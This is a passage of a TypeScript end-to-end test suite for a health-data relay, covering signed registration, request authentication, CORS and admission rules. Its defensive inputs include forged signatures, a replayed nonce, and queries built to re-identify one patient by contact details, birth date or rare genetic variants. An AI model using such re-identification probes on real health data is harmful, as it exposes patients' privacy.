/**
 * The blind relay end to end, in-process: KYB with did:key signatures, the
 * admission pipeline through the HTTP surface, publishing into the transparency
 * log with client-side verification, demand sync and revocation, E2EE drop
 * boxes (real HPKE, two chunks), blind vouchers from escrow, return of results,
 * SMART Health Links with Kill Switch, sweeps, witnesses and human review.
 */
import { randomBytes } from 'node:crypto';
import { existsSync } from 'node:fs';
import path from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { canonicalJson, ed25519KeyPairFromSeed, ed25519Sign, encryptShlFile, fromBase64Url, fromHex, generateHpkeKeyPair, hpkePublicKeyToBase64Url, leafHash, openDrop, parseShlLink, sealDrop, toBase64Url, utf8, verifyConsistency, verifyInclusion, verifySignedTreeHead } from '@lifemesh/dsh-health-core/crypto';
import { blindVoucherSecret, newVoucherSecret, unblindVoucher, verifyVoucherToken, voucherKeyPairFromPublic } from '@lifemesh/dsh-health-core/crypto/blind-voucher';
import { createShlLink, shlViewerUrl } from '@lifemesh/dsh-health-core/crypto';
import { demandFingerprint } from './review/pipeline.ts';
import { sha256Hex } from './review/r6.ts';
import { verifyPlatformSignature } from './signing.ts';
import { MemoryRelayStore } from './store/memory-store.ts';
import { createRuntime, type RelayRuntime } from './relay.ts';
import { buildApp } from './routes.ts';
import { admin, demand, envelopeOf, makeOrg, orgPayload, orgRecord, portal, registerOrg, sign, type TestOrg } from './test-helpers.ts';

const REPO = path.resolve(import.meta.dirname, '../../..');
const VENV_PYTHON = process.env.LIFEMESH_SIDECAR_PYTHON ?? (existsSync(path.join(REPO, '.sidecar-venv/bin/python')) ? path.join(REPO, '.sidecar-venv/bin/python') : 'python3');
const PYTHON = { pythonPath: VENV_PYTHON, sidecarSrcDir: path.join(REPO, 'sidecar/lifemesh-bio-sidecar/src') };

type Review = { decisions: Array<{ rule: string; outcome: string; reasons: string[]; details?: Record<string, unknown> }>; manual_flags: string[]; final: string; risk_points_added: number };
type Submitted = { submission_id: string; demand_id: string; status: string; review: Review };
const json = async <T>(response: Response): Promise<T> => (await response.json()) as T;
const ruleOf = (body: { review: Review }, rule: string) => body.review.decisions.find((decision) => decision.rule === rule)!;

/** ClinicalTrials.gov answers and a witness, behind one injectable `fetch`. */
function fakeNetwork(): { fetch: typeof fetch; registryCalls: string[]; witnessed: Array<{ sth: { tree_size: number }; consistency: unknown[] }> } {
  const studies: Record<string, { status: string; sponsor: string; title: string; collaborators?: string[] }> = {
    NCT04966663: { status: 'RECRUITING', sponsor: 'Global Oncology Research Consortium', title: 'ctDNA-guided therapy in lung cancer', collaborators: ['Example Pharma'] },
    NCT01234567: { status: 'TERMINATED', sponsor: 'Global Oncology Research Consortium', title: 'A stopped trial' },
    NCT08999999: { status: 'RECRUITING', sponsor: 'Some Other University Hospital', title: 'Someone else’s trial' },
  };
  const registryCalls: string[] = [];
  const witnessed: Array<{ sth: { tree_size: number }; consistency: unknown[] }> = [];
  const witnessKey = ed25519KeyPairFromSeed(new Uint8Array(32).fill(7));
  const impl = (async (input: string | URL | Request, init?: RequestInit) => {
    const url = String(input);
    if (url.startsWith('https://witness.example/')) {
      const body = JSON.parse(String(init?.body)) as { sth: { tree_size: number; root_hash: string }; consistency: unknown[] };
      witnessed.push(body);
      return new Response(JSON.stringify({ signature: toBase64Url(ed25519Sign(witnessKey.seed, utf8(`${body.sth.tree_size}:${body.sth.root_hash}`))) }), { status: 200 });
    }
    registryCalls.push(url);
    const id = /studies\/(NCT\d{8})/.exec(url)?.[1] ?? '';
    const study = studies[id];
    if (!study) return new Response(JSON.stringify({ error: 'not found' }), { status: 404 });
    return new Response(JSON.stringify({ protocolSection: { identificationModule: { nctId: id, briefTitle: study.title }, statusModule: { overallStatus: study.status }, sponsorCollaboratorsModule: { leadSponsor: { name: study.sponsor }, collaborators: (study.collaborators ?? []).map((name) => ({ name })) } } }), { status: 200, headers: { 'content-type': 'application/json' } });
  }) as typeof fetch;
  return { fetch: impl, registryCalls, witnessed };
}

describe('blind relay, end to end', () => {
  let runtime: RelayRuntime;
  let app: ReturnType<typeof buildApp>;
  let network: ReturnType<typeof fakeNetwork>;
  let org: TestOrg;
  let nowMs: number;
  /** Everything the app's error handler saw; asserted empty at the end. */
  const unhandled: string[] = [];
  const advance = (hours: number) => {
    nowMs += hours * 3_600_000;
  };
  /** Same-origin blob access, the way a client follows an upload / download URL. */
  const put = (url: string, body: Uint8Array) => app.request(url.replace('http://relay.test', ''), { method: 'PUT', body: new Uint8Array(body) });
  const get = (url: string) => app.request(url.replace('http://relay.test', ''));

  const submit = async (manifest: ReturnType<typeof demand>, extra: Record<string, unknown> = {}, who?: TestOrg): Promise<Response> => portal(app, who ?? org, 'POST', '/v1/portal/demands', envelopeOf(who ?? org, manifest, extra));

  beforeAll(async () => {
    nowMs = Date.parse('2026-12-20T09:00:00Z');
    network = fakeNetwork();
    runtime = await createRuntime({
      logKeySeed: new Uint8Array(32).fill(1),
      platformKeySeed: new Uint8Array(32).fill(2),
      adminToken: 'admin-token',
      autoKyb: true,
      autoPublish: true,
      publicBaseUrl: 'http://relay.test',
      registry: { fetchImpl: network.fetch },
      witnesses: ['https://witness.example/sth'],
      logger: { info() {}, warn() {}, error: (message, fields) => void unhandled.push(`${message} ${JSON.stringify(fields)}`) },
      now: () => new Date(nowMs),
      pythonPath: PYTHON.pythonPath,
      sidecarSrcDir: PYTHON.sidecarSrcDir,
      similarity: { windowDays: 30, semanticThreshold: 0.9, maxSimilarSubmissions: 3, freezeHours: 72 },
    });
    app = buildApp(runtime);
    org = await makeOrg();
    await registerOrg(app, org);
  }, 120_000);

  afterAll(async () => {
    await runtime?.close();
    // No request ever reached the generic 500 handler.
    expect(unhandled, unhandled.join('\n')).toEqual([]);
  });

  it('publishes its keys and health', async () => {
    const keys = await json<Record<string, unknown>>(await app.request('/v1/keys'));
    expect(keys).toMatchObject({ log_id: 'lifemesh-tlog-2026', log_key: toBase64Url(ed25519KeyPairFromSeed(new Uint8Array(32).fill(1)).publicKeyBytes), platform_key: toBase64Url(ed25519KeyPairFromSeed(new Uint8Array(32).fill(2)).publicKeyBytes) });
    expect(await json(await app.request('/healthz'))).toMatchObject({ ok: true, tree_size: 0, store: 'memory', blobs: 'memory' });
  });

  it('lets the browser portal call the API cross-origin: preflight allows the signed headers, and an allowlist is honoured', async () => {
    const preflight = await app.request('/v1/portal/demands', { method: 'OPTIONS', headers: { origin: 'https://portal.example.org', 'access-control-request-method': 'POST', 'access-control-request-headers': 'content-type,x-lifemesh-org,x-lifemesh-timestamp,x-lifemesh-nonce,x-lifemesh-signature' } });
    expect(preflight.status).toBe(204);
    expect(preflight.headers.get('access-control-allow-origin')).toBe('*');
    expect(preflight.headers.get('access-control-allow-headers')).toContain('x-lifemesh-signature');
    expect(preflight.headers.get('access-control-allow-headers')).toContain('x-drop-receipt-token');
    const upload = await app.request('/v1/blobs/drops/x/0.chunk', { method: 'OPTIONS', headers: { origin: 'https://portal.example.org', 'access-control-request-method': 'PUT' } });
    expect(upload.headers.get('access-control-allow-methods')).toContain('PUT');

    const restricted = await createRuntime({ autoKyb: true, autoPublish: true, adminToken: 't', corsOrigins: ['https://portal.example.org'], registry: { fetchImpl: network.fetch }, now: () => new Date(nowMs) });
    const restrictedApp = buildApp(restricted);
    try {
      const allowed = await restrictedApp.request('/v1/keys', { headers: { origin: 'https://portal.example.org' } });
      expect(allowed.headers.get('access-control-allow-origin')).toBe('https://portal.example.org');
      const other = await restrictedApp.request('/v1/keys', { headers: { origin: 'https://evil.example.org' } });
      expect(other.headers.get('access-control-allow-origin')).toBeNull();
      // A preflight from an origin that is not on the list gets no CORS headers, which is what the browser enforces.
      const denied = await restrictedApp.request('/v1/keys', { method: 'OPTIONS', headers: { origin: 'https://evil.example.org', 'access-control-request-method': 'GET' } });
      expect(denied.headers.get('access-control-allow-origin')).toBeNull();
    } finally {
      await restricted.close();
    }
  });

  describe('KYB and portal authentication', () => {
    it('accepts a did:key-signed KYB submission and rejects bad signatures, keys and grades', async () => {
      const fresh = await makeOrg();
      const response = await app.request('/v1/portal/orgs/kyb', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ org: orgPayload(fresh), kyb_signature: sign(fresh, canonicalJson(orgPayload(fresh))) }) });
      expect(response.status).toBe(201);
      expect(await json(response)).toEqual({ org_id: fresh.did, status: 'verified' });
      const stored = (await runtime.store.orgs.get(fresh.did))!;
      expect(stored).toMatchObject({ org_name: fresh.org_name, kyb_trust_grade: 'A', status: 'verified', hpke_x25519_pubkey: hpkePublicKeyToBase64Url(fresh.hpke.publicKeyRaw), risk_points: 0 });

      const kyb = async (patch: Record<string, unknown>, signatureOver?: unknown) => {
        const payload = { ...orgPayload(fresh), ...patch };
        return app.request('/v1/portal/orgs/kyb', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ org: payload, kyb_signature: sign(fresh, canonicalJson(signatureOver ?? payload)) }) });
      };
      expect(await (await kyb({ contact: 'changed' }, { ...orgPayload(fresh) })).json()).toMatchObject({ error: { code: 'bad_signature' } });
      expect((await (await kyb({ org_id: 'did:web:example.org' })).json()) as { error: { code: string } }).toMatchObject({ error: { code: 'bad_did' } });
      expect((await (await kyb({ hpke_x25519_pubkey: 'aGk=' })).json()) as { error: { code: string } }).toMatchObject({ error: { code: 'bad_hpke_key' } });
      expect((await (await kyb({ hpke_x25519_pubkey: '***' })).json()) as { error: { code: string } }).toMatchObject({ error: { code: 'bad_hpke_key' } });
      expect((await (await kyb({ kyb_trust_grade: 'C' })).json()) as { error: { code: string } }).toMatchObject({ error: { code: 'bad_grade' } });
      expect((await (await kyb({ org_type: 'casino' })).json()) as { error: { code: string } }).toMatchObject({ error: { code: 'bad_org_type' } });
      expect((await (await kyb({ ethics_attestation: { irb_or_ec_id: 'X', issuing_board: 'Y', dua_sha256: 'zz', dua_url: 'https://x' } })).json()) as { error: { code: string } }).toMatchObject({ error: { code: 'bad_dua_hash' } });
      expect((await (await app.request('/v1/portal/orgs/kyb', { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{nope' })).json()) as { error: { code: string } }).toMatchObject({ error: { code: 'invalid_json' } });
    });

    it('requires a fresh, correctly signed request for every portal call', async () => {
      expect((await app.request('/v1/portal/demands/dmd_2026_none')).status).toBe(401);
      const stranger = await makeOrg();
      await registerOrg(app, stranger);
      const wrongKey = await portal(app, stranger, 'GET', '/v1/portal/demands/dmd_2026_none', undefined, { 'x-lifemesh-org': org.did });
      expect((await json<{ error: { code: string } }>(wrongKey)).error.code).toBe('bad_signature');
      const unknown = await portal(app, stranger, 'GET', '/v1/portal/demands/dmd_2026_none', undefined, { 'x-lifemesh-org': 'did:key:z6Mknobody' });
      expect((await json<{ error: { code: string } }>(unknown)).error.code).toBe('unknown_org');
      // Replay: the same nonce twice.
      const { portalSigningBytes, PORTAL_HEADERS } = await import('./signing.ts');
      const timestamp = new Date().toISOString();
      const nonce = randomBytes(16).toString('hex');
      const headers = { 'x-lifemesh-org': org.did, 'x-lifemesh-timestamp': timestamp, 'x-lifemesh-nonce': nonce, 'x-lifemesh-signature': sign(org, portalSigningBytes('GET', '/v1/portal/demands/dmd_2026_none', '', timestamp, nonce)) };
      expect(PORTAL_HEADERS.signature).toBe('x-lifemesh-signature');
      expect((await app.request('/v1/portal/demands/dmd_2026_none', { headers })).status).toBe(404);
      expect((await app.request('/v1/portal/demands/dmd_2026_none', { headers })).status).toBe(409);
      const stale = new Date(Date.now() - 10 * 60_000).toISOString();
      const staleNonce = randomBytes(16).toString('hex');
      const staleHeaders = { 'x-lifemesh-org': org.did, 'x-lifemesh-timestamp': stale, 'x-lifemesh-nonce': staleNonce, 'x-lifemesh-signature': sign(org, portalSigningBytes('GET', '/v1/portal/demands/dmd_2026_none', '', stale, staleNonce)) };
      expect((await json<{ error: { code: string } }>(await app.request('/v1/portal/demands/dmd_2026_none', { headers: staleHeaders }))).error.code).toBe('stale_timestamp');
      // A signature over a different body is refused.
      const tampered = await app.request('/v1/portal/demands', { method: 'POST', headers: { 'content-type': 'application/json', 'x-lifemesh-org': org.did, 'x-lifemesh-timestamp': timestamp, 'x-lifemesh-nonce': randomBytes(16).toString('hex'), 'x-lifemesh-signature': sign(org, portalSigningBytes('POST', '/v1/portal/demands', '{}', timestamp, 'x')) }, body: '{"manifest":{}}' });
      expect(tampered.status).toBe(401);
    });
  });

  describe('admission through the portal', () => {
    it('SCHEMA: a manifest that breaks the schema is rejected with every problem listed, before any other rule runs', async () => {
      const broken = { ...demand(org), demand_id: 'not-a-dmd-id', requested_data_schema: { fhir_resource_types: [], deidentification_preset: 'nope', retention_days: 0 } } as never;
      const body = await json<Submitted>(await submit(broken));
      expect(body.status).toBe('rejected');
      const schema = ruleOf(body, 'SCHEMA');
      expect(schema.reasons.join(' ')).toMatch(/\/demand_id must match pattern/);
      expect(schema.reasons.join(' ')).toMatch(/\/requested_data_schema\/deidentification_preset must be equal to one of the allowed values/);
      expect(schema.reasons.join(' ')).toMatch(/\/requested_data_schema\/retention_days must be >= 1/);
      expect(ruleOf(body, 'R1').outcome).toBe('not_applicable');
      // The rejected submission is kept for the organisation's audit trail (and may be corrected and resubmitted).
      expect((await runtime.store.submissions.getByDemandId('not-a-dmd-id'))!.status).toBe('rejected');
    });

    it('R1: a forged organisation signature, an inflated grade and a duplicate id are rejected', async () => {
      const forged = await json<Submitted>(await submit(demand(org), { org_signature: sign(org, utf8('not the manifest')) }));
      expect(forged.status).toBe('rejected');
      expect(ruleOf(forged, 'R1').reasons.join(' ')).toMatch(/机构 DID 签名无效/);
      expect(forged.review.risk_points_added).toBe(5);
      const before = (await runtime.store.orgs.get(org.did))!.risk_points;
      expect(before).toBe(5);
      const inflated = demand(org);
      inflated.publisher.kyb_trust_grade = 'A+';
      const graded = await json<Submitted>(await submit(inflated));
      expect(ruleOf(graded, 'R1').reasons.join(' ')).toMatch(/KYB 等级虚报/);
      const expired = demand(org);
      expired.expires_at = new Date(nowMs - 1000).toISOString();
      expect(ruleOf(await json<Submitted>(await submit(expired)), 'R1').reasons.join(' ')).toMatch(/已过期/);
      const published = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_dup_original_1' })));
      expect(published.status).toBe('published');
      const duplicate = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_dup_original_1', keywords: ['entirely', 'different', 'vocabulary', 'here'] })));
      expect(duplicate.status).toBe('rejected');
      expect(ruleOf(duplicate, 'R1').reasons.join(' ')).toMatch(/已存在（当前状态 published）/);
    });

    it('an identical re-submission of a published demand is an idempotent replay; anything else under that id is still rejected', async () => {
      const originalManifest = demand(org, { id: 'dmd_2026_replay_1', keywords: ['replay', 'identical', 'resubmission', 'mirror', 'worker'] });
      const original = await json<Submitted>(await submit(originalManifest));
      expect(original.status).toBe('published');
      const sizeBefore = runtime.tlog.size;
      // Same content with fresh timestamps (a deterministic compiler re-run a day later): a replay, answered with the stored record.
      const again = structuredClone(originalManifest);
      again.created_at = new Date(nowMs + 86_400_000).toISOString();
      again.expires_at = new Date(nowMs + 2 * 86_400_000).toISOString();
      const replayResponse = await submit(again);
      expect(replayResponse.status).toBe(200);
      expect(await json<Submitted & { idempotent?: boolean }>(replayResponse)).toMatchObject({ submission_id: original.submission_id, demand_id: 'dmd_2026_replay_1', status: 'published', idempotent: true });
      expect(runtime.tlog.size).toBe(sizeBefore);
      // A forged envelope signature gets no replay shortcut: it goes to review, where the taken id is what R1 reports first …
      const forged = await submit(again, { org_signature: sign(org, utf8('not the manifest')) });
      expect(forged.status).toBe(200);
      const forgedBody = await json<Submitted & { idempotent?: boolean }>(forged);
      expect(forgedBody.idempotent).toBeUndefined();
      expect(forgedBody.status).toBe('rejected');
      expect(ruleOf(forgedBody, 'R1').reasons.join(' ')).toMatch(/已存在/);
      // … nor does another organisation, even with byte-identical content.
      const other = await makeOrg({ org_name: 'Latecomer Analytics' });
      await registerOrg(app, other);
      const theirs = { ...structuredClone(again), publisher: { ...again.publisher, org_id: other.did, org_name: 'Latecomer Analytics' } };
      expect(ruleOf(await json<Submitted>(await portal(app, other, 'POST', '/v1/portal/demands', envelopeOf(other, theirs))), 'R1').reasons.join(' ')).toMatch(/已存在/);
      // The fingerprint ignores only what the relay or the clock fills in.
      expect(demandFingerprint(originalManifest)).toBe(demandFingerprint(again));
      expect(demandFingerprint({ ...again, title: { en: 'Changed' } })).not.toBe(demandFingerprint(again));
    });

    it('R1: registry status and sponsor are looked up live; ChiCTR is held for a human', async () => {
      const sizeBefore = runtime.tlog.size;
      const trial = (who: TestOrg, id: string, extra: Partial<Parameters<typeof demand>[1]> = {}) => demand(who, { id, scenario: 'A_trial', schema: { deidentification_preset: 'patient_initiated_identifiable_trial', retention_days: 30 }, ...extra });
      const recruiter = await makeOrg({ org_type: 'academic_hospital', registry_id: 'NCT04966663', org_name: 'Global Oncology Research Consortium' });
      await registerOrg(app, recruiter);
      const ok = await json<Submitted>(await submit(trial(recruiter, 'dmd_2026_trial_oncology_01'), {}, recruiter));
      expect(ok.status, JSON.stringify(ok.review)).toBe('published');
      expect(ruleOf(ok, 'R1').details).toMatchObject({ registry: { id: 'NCT04966663', status: 'RECRUITING', sponsor: 'Global Oncology Research Consortium' } });
      expect(network.registryCalls.some((url) => url.includes('/studies/NCT04966663') && url.includes('fields=protocolSection'))).toBe(true);

      const stopped = await makeOrg({ org_type: 'academic_hospital', registry_id: 'NCT01234567', org_name: 'Global Oncology Research Consortium' });
      await registerOrg(app, stopped);
      const terminated = await json<Submitted>(await submit(trial(stopped, 'dmd_2026_trial_oncology_02'), {}, stopped));
      expect(terminated.status).toBe('rejected');
      expect(ruleOf(terminated, 'R1').reasons.join(' ')).toMatch(/NCT01234567 当前状态为 TERMINATED，非招募中/);

      const impostor = await makeOrg({ org_type: 'academic_hospital', registry_id: 'NCT08999999', org_name: 'Institute of Unrelated Studies' });
      await registerOrg(app, impostor);
      const spoof = await json<Submitted>(await submit(trial(impostor, 'dmd_2026_trial_oncology_03'), {}, impostor));
      expect(spoof.review.decisions.find((d) => d.rule === 'R1')!.reasons.join(' ')).toMatch(/申办方冲突：注册库申办方为“Some Other University Hospital”/);

      const chictr = await makeOrg({ org_type: 'academic_hospital', registry_id: 'ChiCTR2000123456' });
      await registerOrg(app, chictr);
      const manual = await json<Submitted>(await submit(trial(chictr, 'dmd_2026_trial_oncology_04'), {}, chictr));
      expect(manual.status).toBe('pending_review');
      expect(manual.review.manual_flags.join(' ')).toMatch(/ChiCTR2000123456 来自 CHICTR.*需人工核验/);

      const trialless = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_trial_oncology_05', scenario: 'A_trial', keywords: ['mystery', 'trial', 'anonymous', 'recruiting'] })));
      expect(trialless.status).toBe('rejected');
      expect(ruleOf(trialless, 'R1').reasons.join(' ')).toMatch(/必须声明注册号/);
      // Only the one clean trial reached the log.
      expect(runtime.tlog.size).toBe(sizeBefore + 1);
    });

    it('R2: over-collection is returned for editing, and the edited demand comes back under the same id', async () => {
      const draft = demand(org, { id: 'dmd_2026_wearable_sleep_01', scenario: 'C_longitudinal', keywords: ['sleep', 'wearable', 'actigraphy', 'resting', 'hrv', 'insomnia'], schema: { fhir_resource_types: ['Observation', 'Condition', 'DiagnosticReport', 'DocumentReference'], wearable_metrics: ['sleep_stage_deep_min', 'resting_hr'], deidentification_preset: 'strict_pseudonymized', retention_days: 180 } });
      const returned = await json<Submitted>(await submit(draft));
      expect(returned.status).toBe('returned');
      expect(ruleOf(returned, 'R2').outcome).toBe('return_for_edit');
      expect(ruleOf(returned, 'R2').reasons.join(' ')).toMatch(/无需全部历史诊断记录（Condition, DocumentReference）/);
      expect((await app.request('/v1/demands/dmd_2026_wearable_sleep_01')).status).toBe(404);
      const portalView = await json<{ submission: { status: string; review_history?: unknown[] } }>(await portal(app, org, 'GET', `/v1/portal/demands/${returned.submission_id}`));
      expect(portalView.submission.status).toBe('returned');
      const edited = demand(org, { id: 'dmd_2026_wearable_sleep_01', scenario: 'C_longitudinal', keywords: ['sleep', 'wearable', 'actigraphy', 'resting', 'hrv', 'insomnia'], criteria: draft.eligibility.stage2_llm_criteria, schema: { fhir_resource_types: ['Observation', 'Device', 'Patient'], wearable_metrics: ['sleep_stage_deep_min', 'resting_hr'], deidentification_preset: 'strict_pseudonymized', retention_days: 180, longitudinal_schedule: { interval_days: 7, total_duration_days: 90 } } });
      const resubmitted = await json<Submitted>(await submit(edited));
      expect(resubmitted).toMatchObject({ submission_id: returned.submission_id, status: 'published' });
      const record = (await runtime.store.submissions.getByDemandId('dmd_2026_wearable_sleep_01'))!;
      expect(record.review_history).toHaveLength(1);
      expect(record.review_history![0]!.final).toBe('returned');
      expect((await json<{ manifest: { demand_id: string } }>(await app.request('/v1/demands/dmd_2026_wearable_sleep_01'))).manifest.demand_id).toBe('dmd_2026_wearable_sleep_01');
    });

    it('R3: exact ages, identity matches and rare-variant fingerprints are hard rejections that cost risk points', async () => {
      const before = (await runtime.store.orgs.get(org.did))!.risk_points;
      const dob = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_exact_age_probe_1', ageMin: 47, ageMax: 47, keywords: ['forty', 'seven', 'exact', 'birthyear', 'pinpoint'] })));
      expect(dob.status).toBe('rejected');
      expect(ruleOf(dob, 'R3').outcome).toBe('reject');
      expect(JSON.stringify(ruleOf(dob, 'R3').details)).toMatch(/跨度 0 岁，小于 2 岁/);
      expect(dob.review.risk_points_added).toBe(10);

      const identityElm = {
        library: {
          identifier: { id: 'Bad' },
          usings: { def: [{ localIdentifier: 'System', uri: 'urn:hl7-org:elm-types:r1' }] },
          statements: { def: [{ name: 'Evil', context: 'Patient', expression: { type: 'And', operand: [
            { type: 'Equal', operand: [{ type: 'Property', path: 'telecom.value', source: { type: 'AliasRef', name: 'Patient' } }, { type: 'Literal', valueType: { name: '{urn:hl7-org:elm-types:r1}String' }, value: 'someone@example.com' }] },
            { type: 'Equal', operand: [{ type: 'Property', path: 'address.postalCode', source: { type: 'AliasRef', name: 'Patient' } }, { type: 'Literal', valueType: { name: '{urn:hl7-org:elm-types:r1}String' }, value: '100101' }] },
            { type: 'Equal', operand: [{ type: 'Property', path: 'birthDate', source: { type: 'AliasRef', name: 'Patient' } }, { type: 'Date', year: { value: 1981 }, month: { value: 3 }, day: { value: 4 } }] },
          ] } }] },
        },
      };
      const identity = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_exact_age_probe_2', keywords: ['identity', 'lookup', 'singling', 'probe'], elm: identityElm })));
      expect(identity.status).toBe('rejected');
      const r3 = ruleOf(identity, 'R3');
      expect(r3.reasons).toEqual(expect.arrayContaining([expect.stringMatching(/出生日期/), expect.stringMatching(/姓名\/联系方式/)]));
      expect(JSON.stringify(r3.details)).toMatch(/so\*\*\*@example\.com/);
      expect(JSON.stringify(r3.details)).not.toContain('someone@example.com');
      // The pipeline stops at the first hard rejection: R2/R4/R5/R6 were not worth running.
      expect(ruleOf(identity, 'R2').outcome).toBe('not_applicable');

      const rare = (id: string, rsid: string) => ({ probe_id: id, probe_type: 'variant_exact' as const, gene_symbol: 'GENE', rsid });
      const fingerprint = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_exact_age_probe_3', keywords: ['genotype', 'fingerprint', 'triple', 'conjunct'], probes: [rare('p1', 'rs00000001'), rare('p2', 'rs00000002'), rare('p3', 'rs00000003')] })));
      expect(fingerprint.status).toBe('rejected');
      expect(ruleOf(fingerprint, 'R3').reasons.join(' ')).toMatch(/3 个非连锁罕见位点/);
      expect(fingerprint.review.risk_points_added).toBe(25);
      expect((await runtime.store.orgs.get(org.did))!.risk_points).toBe(before + 10 + 20 + 25);

      const paediatric = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_paeds_band_01', ageMin: 6, ageMax: 9, keywords: ['paediatric', 'asthma', 'school', 'age', 'children'] })));
      expect(paediatric.status).toBe('pending_review');
      expect(paediatric.review.manual_flags.join(' ')).toMatch(/R3: 年龄区间 \[6, 9\] 跨度 3 岁：儿科放宽/);
      // A human approves it, and only then is it published.
      expect((await admin(app, runtime, 'POST', `/v1/admin/submissions/${paediatric.submission_id}/review`, { decision: 'approve', note: 'Paediatric asthma network, IRB-2026-0412 covers ages 6–9' })).status).toBe(200);
      expect((await runtime.store.submissions.get(paediatric.submission_id))!.status).toBe('published');
    });

    it('R4: incentives must be covered by escrow × 1.25; shortage suspends, a top-up republishes under the same id', async () => {
      const incentive = { enabled: true as const, per_participant_usd_cents: 20000, max_participants_funded: 10, escrow_commitment_id: 'esc_demo_001' };
      const funded = () => demand(org, { id: 'dmd_2026_incentive_escrow_1', keywords: ['incentive', 'voucher', 'compensation', 'escrow', 'funded'], incentive, schema: { retention_days: 60 } });
      const unfunded = await json<Submitted>(await submit(funded()));
      expect(unfunded.status).toBe('suspended');
      expect(ruleOf(unfunded, 'R4')).toMatchObject({ outcome: 'suspend', details: { required_cents: 250000, locked_cents: 0 } });
      expect((await app.request('/v1/demands/dmd_2026_incentive_escrow_1')).status).toBe(404);
      // A human cannot wave an unfunded demand through.
      const refused = await admin(app, runtime, 'POST', `/v1/admin/submissions/${unfunded.submission_id}/review`, { decision: 'approve', note: 'looks fine' });
      expect(refused.status).toBe(409);
      expect((await json<{ error: { code: string } }>(refused)).error.code).toBe('escrow_unfunded');

      const short = await json<{ locked_usd_cents: number }>(await portal(app, org, 'POST', '/v1/portal/escrow/deposits', { commitment_id: 'esc_demo_001', amount_usd_cents: 100000 }));
      expect(short.locked_usd_cents).toBe(100000);
      expect((await json<Submitted>(await submit(funded()))).status).toBe('suspended');
      const topped = await json<{ locked_usd_cents: number }>(await portal(app, org, 'POST', '/v1/portal/escrow/deposits', { commitment_id: 'esc_demo_001', amount_usd_cents: 150000 }));
      expect(topped.locked_usd_cents).toBe(250000);
      const bad = await portal(app, org, 'POST', '/v1/portal/escrow/deposits', { commitment_id: 'esc_demo_001', amount_usd_cents: -5 });
      expect(bad.status).toBe(400);
      const republished = await json<Submitted>(await submit(funded()));
      expect(republished).toMatchObject({ submission_id: unfunded.submission_id, status: 'published' });
      expect((await runtime.store.submissions.get(unfunded.submission_id))!.review_history!.map((r) => r.final)).toEqual(['suspended', 'suspended']);

      const mirror = await makeOrg({ org_type: 'public_trial_mirror', org_name: 'Open Trial Mirror' });
      await registerOrg(app, mirror);
      const publicIncentive = demand(mirror, { id: 'dmd_2026_mirror_incentive_1', keywords: ['mirror', 'public', 'goodwill', 'registry'], incentive: { ...incentive, escrow_commitment_id: 'esc_mirror_001' } });
      expect(ruleOf(await json<Submitted>(await submit(publicIncentive, {}, mirror)), 'R4').outcome).toBe('reject');
    });

    it('R5: a one-condition probe series freezes the organisation; a duplicate is returned; dense series freeze', async () => {
      const prober = await makeOrg({ org_name: 'Differential Probers Ltd' });
      await registerOrg(app, prober);
      const keywords = ['nsclc', 'egfr', 'osimertinib', 'retrospective', 'asian', 'cohort', 'response', 'biomarker'];
      const probe = (id: string, ageMin: number, ageMax: number) => demand(prober, { id, keywords, ageMin, ageMax, icd: 'C34.9', criteria: [{ type: 'inclusion', text: 'Adults with EGFR-mutant NSCLC' }, { type: 'exclusion', text: 'Prior osimertinib' }] });
      expect((await json<Submitted>(await submit(probe('dmd_2026_probe_series_01', 40, 50), {}, prober))).status).toBe('published');
      const tweaked = await json<Submitted>(await submit(probe('dmd_2026_probe_series_02', 41, 50), {}, prober));
      expect(tweaked.status).toBe('frozen');
      expect(ruleOf(tweaked, 'R5')).toMatchObject({ outcome: 'freeze', details: { most_similar: [expect.objectContaining({ demand_id: 'dmd_2026_probe_series_01', changed_conditions: 1 })] } });
      const frozen = (await runtime.store.orgs.get(prober.did))!;
      expect(frozen.status).toBe('frozen');
      expect(frozen.frozen_until).toBe(new Date(nowMs + 72 * 3_600_000).toISOString());
      expect(frozen.risk_points).toBe(20);
      const blocked = await json<Submitted>(await submit(demand(prober, { id: 'dmd_2026_probe_series_03', keywords: ['something', 'else', 'entirely', 'benign'] }), {}, prober));
      expect(blocked.status).toBe('frozen');
      expect(ruleOf(blocked, 'R5').reasons.join(' ')).toMatch(/冻结期/);

      expect((await admin(app, runtime, 'POST', `/v1/admin/orgs/${encodeURIComponent(prober.did)}/unfreeze`)).status).toBe(200);
      expect((await runtime.store.orgs.get(prober.did))!.status).toBe('verified');
      const unfrozen = await json<Submitted>(await submit(demand(prober, { id: 'dmd_2026_probe_series_04', keywords: ['melanoma', 'braf', 'immunotherapy', 'sunburn', 'dermatology'] }), {}, prober));
      expect(unfrozen.status).toBe('published');

      // The very same eligibility under a new id is returned, not frozen.
      const duplicator = await makeOrg({ org_name: 'Duplicate Datasets Inc' });
      await registerOrg(app, duplicator);
      const original = demand(duplicator, { id: 'dmd_2026_dupe_original_01', keywords, ageMin: 40, ageMax: 50, icd: 'C34.9' });
      expect((await json<Submitted>(await submit(original, {}, duplicator))).status).toBe('published');
      const again = await json<Submitted>(await submit(demand(duplicator, { id: 'dmd_2026_dupe_original_02', keywords, ageMin: 40, ageMax: 50, icd: 'C34.9' }), {}, duplicator));
      expect(again.status).toBe('returned');
      expect(ruleOf(again, 'R5').reasons.join(' ')).toMatch(/与已发布需求 dmd_2026_dupe_original_01 的入排条件完全相同/);
      expect((await runtime.store.orgs.get(duplicator.did))!.status).toBe('verified');

      // Three similar published demands differing in ≥ 2 conditions each, then a fourth: the density budget trips.
      const denseOrg = await makeOrg({ org_name: 'Dense Submissions GmbH' });
      await registerOrg(app, denseOrg);
      const codes = ['C34.9', 'C34.1', 'C34.2', 'C34.3', 'C34.8'];
      for (const [index, code] of codes.slice(0, 3).entries()) {
